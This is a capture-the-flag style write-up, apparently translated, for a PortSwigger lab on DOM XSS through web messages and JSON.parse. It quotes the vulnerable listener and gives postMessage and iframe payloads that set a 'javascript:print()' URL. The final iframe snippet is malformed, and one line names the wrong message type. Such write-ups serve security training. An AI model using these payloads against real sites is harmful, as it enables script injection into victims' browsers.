---
title: "XSS DOM with Web Messages and json.parse | PortSwigger"
description: >-
  XSS DOM with Web Messages and json.parse notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code-branch
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# XSS DOM with Web Messages and json.parse

### DOM XSS Using Web Messages and JSON.parse

{% embed URL="https://portswigger.net/web-security/dom-based/controlling-the-web-message-source/lab-dom-XSS-using-web-messages-and-json-parse" %}

This document reformulates and translates into French the notes provided on the lab (PortSwigger): it describes the vulnerable code, how it interprets messages, and the payload used to call `print()` via a `iframe`.

Description of the vulnerable script

The script dynamically creates a `iframe` tag and remote control via messages received by the `postMessage` event. It can load a URL, adjust the size of the player and scroll it into the page.

```javascript
<script>
window.addEventListener('message', function(e) {
    var iframe = document.createElement('iframe'),
        ACMEplayer = {element: iframe},
        d;

    document.body.appendChild(iframe);

    try {
        d = JSON.parse(e.data);
    } catch(e) {
        return;
    }

    switch(d.type) {
        case "page-load":
            ACMEplayer.element.scrollIntoView();
            break;

        case "load-channel":
            ACMEplayer.element.src = d.url;
            break;

        case "player-height-changed":
            ACMEplayer.element.style.width = d.width + "px";
            ACMEplayer.element.style.height = d.height + "px";
            break;
    }
}, false);
</script>
```

<figure><img src="../../.gitbook/assets/{9AA2E293-698F-467F-B999-AF6D94227B80}.png" alt=""><figcaption></figcaption></figure>

### `postMessage` Message Example

Sending a stringed JSON message allows the script to interpret the requested action.

Load a normal URL:

```javascript
window.postMessage(JSON.stringify({
  type: "load-channel",
  url: "https://jord4n.pro"
}), "*");
```

<figure><img src="../../.gitbook/assets/{F44BA329-510F-4498-875F-388807192C72}.png" alt=""><figcaption></figcaption></figure>

Use a `JavaScript:` schema to run code (here call `print()`):

```javascript
window.postMessage(JSON.stringify({
  type: "load-channel",
  url: "javascript:print()"
}), "*");
```

<figure><img src="../../.gitbook/assets/{97D8AF92-6E52-40C4-80E7-0F79B0FB1F70}.png" alt=""><figcaption></figcaption></figure>

On the operating server, you can drop an HTML page with a `iframe` pointing to the vulnerable page and post the `load-string` message with `URL: "JavaScript:print()"` when loading the iframe.

```javascript
<iframe
  src="https://0ab900e304d6807a80b30312007a000d.web-security-academy.net/"
  width="500"
  height="500"
 onload="this.contentWindow.postMessage(JSON.stringify({type:"load-channel",url:"javascript:print()"}),"*"); "
</iframe>
```
